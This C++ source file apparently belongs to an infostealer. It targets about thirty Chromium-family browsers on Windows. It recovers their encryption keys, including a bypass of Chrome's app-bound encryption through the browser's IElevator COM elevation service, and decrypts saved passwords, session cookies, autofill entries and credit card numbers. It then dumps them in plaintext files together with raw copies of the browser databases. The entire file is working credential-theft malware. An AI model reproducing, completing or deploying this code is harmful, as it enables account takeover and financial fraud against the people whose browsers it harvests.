#include "browsers.h"
#include "cfg.h"
#include "crypto.h"
#include "sqlite.h"
#include "util.h"

#include <objbase.h>

namespace vsp::browsers {

namespace {

// ---------------------------------------------------------------- COM vtable
// Only DecryptData is called; the two preceding slots must exist for the layout.
struct IElevator : IUnknown {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(
        const wchar_t*, const wchar_t*, const wchar_t*, const wchar_t*,
        DWORD, const wchar_t*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(
        int level, const BSTR plain, BSTR* cipher, DWORD* err) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(
        const BSTR cipher, BSTR* plain, DWORD* err) = 0;
};

struct Clsid {
    const char* browser;
    const char* clsid;
    const char* iid;
};

constexpr Clsid kClsid[] = {
    { "chrome",  "{4DC3E181-E14B-4A21-B022-59FC669B0914}", "{B88C45B9-8825-4629-B83E-77CC67D9CEED}" },
    { "chrome beta",  "{C77C8482-92A3-4FF0-96E7-B86A38E75459}", "{463ABECF-410D-407F-8AF5-0DF35A005CC8}" },
    { "chrome dev",   "{A566DF5A-4381-4D2C-B464-62F87880C2F5}", "{BB2AA26B-343A-4072-8B6F-80557B8CE571}" },
    { "chrome canary","{F601D0C5-2396-4A29-B019-D9B07FCA1A30}", "{4F7CE041-28E9-484F-9DD0-61A8CACEFEE4}" },
    { "brave",   "{576B31AF-6369-4B6B-8560-E4B203A97A8B}", "{F396861E-0C8E-4C71-8256-2FAE6D759C9E}" },
    { "edge",    "{1FCBE96C-1697-43AF-9140-29FBADB8DDA0}", "{B88C45B9-8825-4629-B83E-77CC67D9CEED}" },
};

const Clsid* clsid_for(const std::wstring& browser) {
    std::string want = to_lower(narrow(browser));
    for (auto& c : kClsid) if (want == c.browser) return &c;
    if (want.find("chrome") != std::string::npos) return &kClsid[0];
    if (want.find("edge")   != std::string::npos) return &kClsid[5];
    if (want.find("brave")  != std::string::npos) return &kClsid[4];
    return nullptr;
}

// -------------------------------------------------------------- json scraping
std::string json_string(const std::string& json, const char* key) {
    std::string needle = std::string("\"") + key + "\"";
    size_t p = json.find(needle);
    if (p == std::string::npos) return {};
    p = json.find(':', p + needle.size());
    if (p == std::string::npos) return {};
    p = json.find('"', p);
    if (p == std::string::npos) return {};
    size_t e = json.find('"', p + 1);
    if (e == std::string::npos) return {};
    return json.substr(p + 1, e - p - 1);
}

// ------------------------------------------------------------------- DPAPI
bool dpapi(const Byte& in, bool machine, Byte& out) {
    if (in.empty()) return false;
    DATA_BLOB src{ (DWORD)in.size(), const_cast<BYTE*>(in.data()) };
    DATA_BLOB dst{};
    DWORD flags = machine ? CRYPTPROTECT_LOCAL_MACHINE : 0;
    if (!CryptUnprotectData(&src, nullptr, nullptr, nullptr, nullptr, flags, &dst)) return false;
    out.assign(dst.pbData, dst.pbData + dst.cbData);
    LocalFree(dst.pbData);
    return true;
}

bool legacy_key(const std::wstring& user_data, Byte& key) {
    Byte raw;
    if (!fs::read_file(fs::join(user_data, L"Local State"), raw, 1 << 20)) return false;

    std::string b64 = json_string(std::string(raw.begin(), raw.end()), "encrypted_key");
    if (b64.empty()) return false;

    Byte blob = b64_decode(b64);
    if (blob.size() < 6 || memcmp(blob.data(), "DPAPI", 5) != 0) return false;

    Byte stripped(blob.begin() + 5, blob.end());
    return dpapi(stripped, false, key) && key.size() == 32;
}

bool abe_key_dpapi(const std::wstring& user_data, Byte& key) {
    Byte raw;
    if (!fs::read_file(fs::join(user_data, L"Local State"), raw, 1 << 20)) return false;

    std::string b64 = json_string(std::string(raw.begin(), raw.end()), "app_bound_encrypted_key");
    if (b64.empty()) return false;

    Byte blob = b64_decode(b64);
    if (blob.size() < 8 || memcmp(blob.data(), "APPB", 4) != 0) return false;

    // Outer layer is machine scope: decryptable by any local user.
    Byte inner;
    if (!dpapi(Byte(blob.begin() + 4, blob.end()), true, inner)) return false;

    Byte plain;
    if (!dpapi(inner, false, plain)) return false;

    // [u32 vlen][validation_data][u32 klen][key]
    if (plain.size() < 8) return false;
    u32 vlen = 0;
    memcpy(&vlen, plain.data(), 4);
    if ((size_t)vlen + 8 > plain.size()) return false;
    u32 klen = 0;
    memcpy(&klen, plain.data() + 4 + vlen, 4);
    if (klen != 32 || (size_t)vlen + 8 + klen > plain.size()) return false;

    key.assign(plain.begin() + 4 + vlen + 4, plain.begin() + 4 + vlen + 4 + 32);
    return true;
}

bool abe_key_com(const std::wstring& user_data, const std::wstring& browser, Byte& key) {
    const Clsid* ids = clsid_for(browser);
    if (!ids) return false;

    Byte raw;
    if (!fs::read_file(fs::join(user_data, L"Local State"), raw, 1 << 20)) return false;

    std::string b64 = json_string(std::string(raw.begin(), raw.end()), "app_bound_encrypted_key");
    if (b64.empty()) return false;

    Byte blob = b64_decode(b64);
    if (blob.size() < 8 || memcmp(blob.data(), "APPB", 4) != 0) return false;

    CLSID clsid{}, iid{};
    if (FAILED(CLSIDFromString(widen(ids->clsid).c_str(), &clsid))) return false;
    if (FAILED(CLSIDFromString(widen(ids->iid).c_str(), &iid))) return false;

    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    bool uninit = SUCCEEDED(hr);
    if (hr == RPC_E_CHANGED_MODE) uninit = false;
    VSP_DEFER(if (uninit) CoUninitialize());

    IElevator* elev = nullptr;
    if (FAILED(CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, (void**)&elev)) || !elev)
        return false;
    VSP_DEFER(elev->Release());

    CoSetProxyBlanket(elev, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, nullptr,
                      RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_IMP_LEVEL_IMPERSONATE,
                      nullptr, EOAC_DYNAMIC_CLOAKING);

    Byte payload(blob.begin() + 4, blob.end());
    BSTR in = SysAllocStringByteLen((const char*)payload.data(), (UINT)payload.size());
    if (!in) return false;
    VSP_DEFER(SysFreeString(in));

    BSTR out = nullptr;
    DWORD err = 0;
    if (FAILED(elev->DecryptData(in, &out, &err)) || !out) return false;
    VSP_DEFER(SysFreeString(out));

    UINT len = SysStringByteLen(out);
    if (len < 32) return false;

    const u8* p = (const u8*)out;
    u32 vlen = 0;
    memcpy(&vlen, p, 4);
    if (4 + vlen + 4 + 32 > len) {
        key.assign(p, p + 32);           // some builds return the raw key
        return true;
    }
    u32 klen = 0;
    memcpy(&klen, p + 4 + vlen, 4);
    if (klen != 32) { key.assign(p, p + 32); return true; }

    key.assign(p + 4 + vlen + 4, p + 4 + vlen + 4 + 32);
    return true;
}

// -------------------------------------------------------------------- paths
std::vector<std::wstring> profiles(const Target& t) {
    std::vector<std::wstring> out;

    auto push_if_profile = [&](const std::wstring& dir) {
        if (fs::exists(fs::join(dir, L"Login Data")) ||
            fs::exists(fs::join(dir, L"Network\\Cookies")) ||
            fs::exists(fs::join(dir, L"Cookies")) ||
            fs::exists(fs::join(dir, L"Preferences")))
            out.push_back(dir);
    };

    push_if_profile(t.user_data);          // opera-style and single-profile installs

    if (!t.opera_layout) {
        for (auto& child : fs::list_dir(t.user_data, true)) {
            if (out.size() >= 30) break;
            push_if_profile(fs::join(t.user_data, child));
        }
    } else {
        for (auto& child : fs::list_dir(t.user_data, true)) {
            if (out.size() >= 30) break;
            if (child == L"Default" || child.rfind(L"Profile", 0) == 0)
                push_if_profile(fs::join(t.user_data, child));
        }
    }
    return out;
}

std::wstring cookies_path(const std::wstring& profile) {
    std::wstring modern = fs::join(profile, L"Network\\Cookies");
    if (fs::exists(modern)) return modern;
    return fs::join(profile, L"Cookies");
}

} // namespace

// --------------------------------------------------------------------- sink
void Sink::raw_dir(const std::wstring& browser, const std::wstring& profile) {
    std::wstring p = fs::join(fs::join(root, L"Raw"), browser);
    p = fs::join(p, profile);
    fs::ensure_dir(p);
}

void Sink::password(const std::wstring& browser, const std::wstring& profile,
                    const std::wstring& url, const std::wstring& user,
                    const std::wstring& pass, const std::string& note) {
    if (user.empty() && pass.empty()) return;

    std::string sig = narrow(url) + "|" + narrow(user) + "|" + narrow(pass);
    u64 h = fnv1a(sig.c_str());

    std::lock_guard lk(mtx_);
    if (!seen_pw_.insert(h).second) return;
    if (pass_count >= CFG_MAX_PASSWORDS) return;

    std::string body;
    body += "URL: "     + narrow(url)  + "\r\n";
    body += "USER: "    + narrow(user) + "\r\n";
    body += "PASS: "    + narrow(pass) + "\r\n";
    body += "BROWSER: " + narrow(browser) + " | PROFILE: " + narrow(profile);
    if (!note.empty()) body += " | " + note;
    body += "\r\n---\r\n";

    fs::append_text(fs::join(root, L"Passwords.txt"), body);
    ++pass_count;
}

void Sink::cookie(const std::wstring& browser, const std::wstring& profile,
                  const std::wstring& host, const std::wstring& name,
                  const std::wstring& value, const std::wstring& path,
                  i64 expires, bool secure, bool http_only, const std::string& note) {
    if (name.empty()) return;

    std::string sig = narrow(host) + "|" + narrow(name);
    u64 h = fnv1a(sig.c_str());

    std::lock_guard lk(mtx_);
    if (!seen_ck_.insert(h).second) return;
    if (cookie_count >= CFG_MAX_COOKIES) return;

    std::string body;
    body += "HOST: "   + narrow(host)  + "\r\n";
    body += "NAME: "   + narrow(name)  + "\r\n";
    body += "VALUE: "  + narrow(value) + "\r\n";
    body += "PATH: "   + narrow(path)  + " | EXP: " + std::to_string(expires);
    body += std::string(" | SEC: ") + (secure ? "1" : "0");
    body += std::string(" | HTTPONLY: ") + (http_only ? "1" : "0");
    body += "\r\nBROWSER: " + narrow(browser) + " | PROFILE: " + narrow(profile);
    if (!note.empty()) body += " | " + note;
    body += "\r\n---\r\n";

    fs::append_text(fs::join(root, L"Cookies.txt"), body);
    ++cookie_count;
}

void Sink::autofill(const std::wstring& browser, const std::wstring& profile,
                    const std::wstring& field, const std::wstring& value) {
    if (value.empty()) return;
    std::lock_guard lk(mtx_);
    if (autofill_count >= CFG_MAX_AUTOFILL) return;

    std::string body = "FIELD: " + narrow(field) + "\r\nVALUE: " + narrow(value) +
                       "\r\nBROWSER: " + narrow(browser) + " | PROFILE: " + narrow(profile) +
                       "\r\n---\r\n";
    fs::append_text(fs::join(root, L"Autofill.txt"), body);
    ++autofill_count;
}

void Sink::note(const std::wstring& line) {
    std::lock_guard lk(mtx_);
    fs::append_text(fs::join(root, L"Notes.txt"), narrow(line) + "\r\n");
}

// ------------------------------------------------------------------- targets
std::vector<Target> targets() {
    std::vector<Target> out;
    std::wstring la = fs::local_appdata(), ad = fs::app_data();

    auto add = [&](const char* name, const std::wstring& path, bool opera = false) {
        if (path.empty()) return;
        out.push_back({ widen(name), path, opera });
    };

    add("chrome",            fs::join(la, L"Google\\Chrome\\User Data"));
    add("chrome beta",       fs::join(la, L"Google\\Chrome Beta\\User Data"));
    add("chrome dev",        fs::join(la, L"Google\\Chrome Dev\\User Data"));
    add("chrome canary",     fs::join(la, L"Google\\Chrome SxS\\User Data"));
    add("chrome for testing",fs::join(la, L"Google\\Chrome for Testing\\User Data"));
    add("edge",              fs::join(la, L"Microsoft\\Edge\\User Data"));
    add("edge beta",         fs::join(la, L"Microsoft\\Edge Beta\\User Data"));
    add("edge dev",          fs::join(la, L"Microsoft\\Edge Dev\\User Data"));
    add("brave",             fs::join(la, L"BraveSoftware\\Brave-Browser\\User Data"));
    add("vivaldi",           fs::join(la, L"Vivaldi\\User Data"));
    add("opera",             fs::join(ad, L"Opera Software\\Opera Stable"), true);
    add("opera gx",          fs::join(ad, L"Opera Software\\Opera GX Stable"), true);
    add("opera crypto",      fs::join(ad, L"Opera Software\\Opera Crypto Stable"), true);
    add("yandex",            fs::join(la, L"Yandex\\YandexBrowser\\User Data"));
    add("chromium",          fs::join(la, L"Chromium\\User Data"));
    add("thorium",           fs::join(la, L"Thorium\\User Data"));
    add("iridium",           fs::join(la, L"Iridium\\User Data"));
    add("slimjet",           fs::join(la, L"Slimjet\\User Data"));
    add("srware iron",       fs::join(la, L"SRWare Iron\\User Data"));
    add("epic",              fs::join(la, L"Epic Privacy Browser\\User Data"));
    add("dragon",            fs::join(la, L"Comodo\\Dragon\\User Data"));
    add("coc coc",           fs::join(la, L"CocCoc\\Browser\\User Data"));
    add("360",               fs::join(la, L"360Browser\\Browser\\User Data"));
    add("qq browser",        fs::join(la, L"Tencent\\QQBrowser\\User Data"));
    add("sogou",             fs::join(la, L"SogouExplorer\\User Data"));
    add("whale",             fs::join(la, L"Naver\\Naver Whale\\User Data"));
    add("arc",               fs::join(la, L"Arc\\User Data"));
    add("sidekick",          fs::join(la, L"Sidekick\\User Data"));
    add("wavebox",           fs::join(la, L"Wavebox\\User Data"));
    add("shift",             fs::join(la, L"Shift\\User Data"));

    out.erase(std::remove_if(out.begin(), out.end(),
                             [](const Target& t) { return !fs::is_dir(t.user_data); }),
              out.end());
    return out;
}

// ---------------------------------------------------------------- decryption
std::string decrypt_value(const Byte& in, const KeyResult& legacy, const KeyResult& abe,
                          bool strip_prefix) {
    if (in.size() < 3) return {};

    bool is_v20 = in[0] == 'v' && in[1] == '2' && in[2] == '0';
    bool is_v1x = in[0] == 'v' && in[1] == '1' && (in[2] == '0' || in[2] == '1');

    if (is_v20) {
        if (!abe.ok() || in.size() < 3 + 12 + 16) return {};
        const u8* nonce = in.data() + 3;
        size_t ctLen = in.size() - 3 - 12 - 16;
        const u8* ct  = in.data() + 3 + 12;
        const u8* tag = in.data() + in.size() - 16;

        Byte plain;
        if (!crypto::aes256_gcm_decrypt(abe.key.data(), nonce, ct, ctLen, tag, plain)) return {};
        if (strip_prefix && plain.size() > 32) plain.erase(plain.begin(), plain.begin() + 32);
        return std::string(plain.begin(), plain.end());
    }

    if (is_v1x) {
        if (!legacy.ok() || in.size() <= 3) return {};
        static const u8 kSpace[16] = {
            0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,
            0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20 };

        Byte plain;
        if (crypto::aes256_cbc_decrypt(legacy.key.data(), kSpace,
                                       in.data() + 3, in.size() - 3, plain))
            return std::string(plain.begin(), plain.end());

        // Some forks and newer builds moved v10 to GCM.
        if (in.size() >= 3 + 12 + 16) {
            const u8* nonce = in.data() + 3;
            size_t ctLen = in.size() - 3 - 12 - 16;
            const u8* ct  = in.data() + 3 + 12;
            const u8* tag = in.data() + in.size() - 16;
            if (crypto::aes256_gcm_decrypt(legacy.key.data(), nonce, ct, ctLen, tag, plain))
                return std::string(plain.begin(), plain.end());
        }
        return {};
    }

    // Unprefixed: already plaintext.
    return std::string(in.begin(), in.end());
}

// ------------------------------------------------------------------- harvest
KeyResult recover_key(const std::wstring& user_data, const std::wstring& browser) {
    KeyResult r;

    if (legacy_key(user_data, r.key)) { r.tier = Tier::Legacy; r.note = "legacy"; return r; }
    r.key.clear();

    if (abe_key_dpapi(user_data, r.key)) { r.tier = Tier::AbeDpapi; r.note = "abe/dpapi"; return r; }
    r.key.clear();

    if (abe_key_com(user_data, browser, r.key)) { r.tier = Tier::AbeCom; r.note = "abe/com"; return r; }
    r.key.clear();
    return r;
}

void harvest(const Target& t, Sink& sink, const std::wstring& temp_root) {
    std::wstring local_tmp = fs::join(temp_root, rand_hex(6));
    fs::ensure_dir(local_tmp);
    VSP_DEFER(fs::remove_tree(local_tmp));

    KeyResult legacy, abe;

    // Legacy key: only meaningful for pre-127 installs, but cheap to try.
    if (legacy_key(t.user_data, legacy.key)) legacy.tier = Tier::Legacy;

    // ABE key: tier B then tier C. Required for v20.
    if (abe_key_dpapi(t.user_data, abe.key)) abe.tier = Tier::AbeDpapi;
    else if (abe_key_com(t.user_data, t.name, abe.key)) abe.tier = Tier::AbeCom;

    if (!legacy.ok() && !abe.ok()) {
        sink.note(t.name + L": no key recoverable, raw artifacts only");
    }

    auto profs = profiles(t);
    if (profs.empty()) { sink.note(t.name + L": no profiles"); return; }

    // Local State is small and always worth shipping raw.
    sink.raw_dir(t.name, L"_");
    fs::copy_shared(fs::join(t.user_data, L"Local State"),
                    fs::join(fs::join(fs::join(sink.root, L"Raw"), t.name), L"Local State"),
                    1 << 20);

    for (auto& prof : profs) {
        std::wstring tag = prof.substr(prof.find_last_of(L"\\/") + 1);
        std::wstring tmp = fs::join(local_tmp, rand_hex(5));
        fs::ensure_dir(tmp);

        // ---- raw copies
        auto copy_raw = [&](const wchar_t* rel, const wchar_t* as) {
            std::wstring src = fs::join(prof, rel);
            if (!fs::exists(src)) return;
            sink.raw_dir(t.name, tag);
            fs::copy_shared(src, fs::join(fs::join(fs::join(sink.root, L"Raw"), t.name),
                                          fs::join(tag, as)),
                            CFG_MAX_FILE_BYTES);
        };
        copy_raw(L"Login Data", L"Login Data");
        copy_raw(L"Web Data", L"Web Data");
        copy_raw(L"Network\\Cookies", L"Cookies");

        // ---- logins
        std::wstring login_src = fs::join(prof, L"Login Data");
        std::wstring login_tmp = fs::join(tmp, L"login.db");
        if (fs::copy_shared(login_src, login_tmp, CFG_MAX_FILE_BYTES)) {
            db::Db d;
            if (d.open(login_tmp)) {
                std::vector<db::Row> rows;
                if (d.rows("SELECT origin_url, username_value, password_value FROM logins "
                           "WHERE username_value != '' OR password_value != ''",
                           rows, CFG_MAX_PASSWORDS)) {
                    for (auto& row : rows) {
                        if (row.size() < 3) continue;
                        std::wstring url  = widen(row[0].as_text());
                        std::wstring user = widen(row[1].as_text());
                        Byte enc = row[2].blob;
                        if (enc.empty() && row[2].is_text())
                            enc.assign(row[2].text.begin(), row[2].text.end());

                        std::string pass = decrypt_value(enc, legacy, abe, false);
                        sink.password(t.name, tag, url, user, widen(pass), abe.note);
                    }
                }
            }
        }

        // ---- cookies
        std::wstring ck_src = cookies_path(prof);
        std::wstring ck_tmp = fs::join(tmp, L"ck.db");
        if (fs::copy_shared(ck_src, ck_tmp, CFG_MAX_FILE_BYTES)) {
            db::Db d;
            if (d.open(ck_tmp)) {
                std::vector<db::Row> rows;
                if (d.rows("SELECT host_key, name, encrypted_value, value, path, "
                           "expires_utc, is_secure, is_httponly FROM cookies",
                           rows, CFG_MAX_COOKIES)) {
                    for (auto& row : rows) {
                        if (row.size() < 8) continue;

                        std::wstring host = widen(row[0].as_text());
                        std::wstring name = widen(row[1].as_text());
                        if (name.empty()) continue;

                        std::wstring value = widen(row[3].as_text());
                        if (value.empty() && !row[2].blob.empty())
                            value = widen(decrypt_value(row[2].blob, legacy, abe));

                        sink.cookie(t.name, tag, host, name, value,
                                    widen(row[4].as_text()), row[5].num,
                                    row[6].num != 0, row[7].num != 0, abe.note);
                    }
                }
            }
        }

        // ---- autofill and cards
        std::wstring wd_src = fs::join(prof, L"Web Data");
        std::wstring wd_tmp = fs::join(tmp, L"wd.db");
        if (fs::copy_shared(wd_src, wd_tmp, CFG_MAX_FILE_BYTES)) {
            db::Db d;
            if (d.open(wd_tmp)) {
                std::vector<db::Row> rows;
                if (d.rows("SELECT name, value FROM autofill WHERE value != ''",
                           rows, CFG_MAX_AUTOFILL)) {
                    for (auto& row : rows) {
                        if (row.size() < 2) continue;
                        sink.autofill(t.name, tag, widen(row[0].as_text()),
                                      widen(row[1].as_text()));
                    }
                }
                std::vector<db::Row> cards;
                if (d.rows("SELECT name_on_card, card_number_encrypted, "
                           "expiration_month, expiration_year FROM credit_cards", cards, 200)) {
                    for (auto& row : cards) {
                        if (row.size() < 4) continue;
                        std::string num = decrypt_value(row[1].blob, legacy, abe, false);
                        sink.autofill(t.name, tag, L"card",
                                      widen(row[0].as_text() + " | " + num + " | " +
                                            row[2].as_text() + "/" + row[3].as_text()));
                    }
                }
            }
        }

        fs::remove_tree(tmp);
    }
}

} // namespace vsp::browsers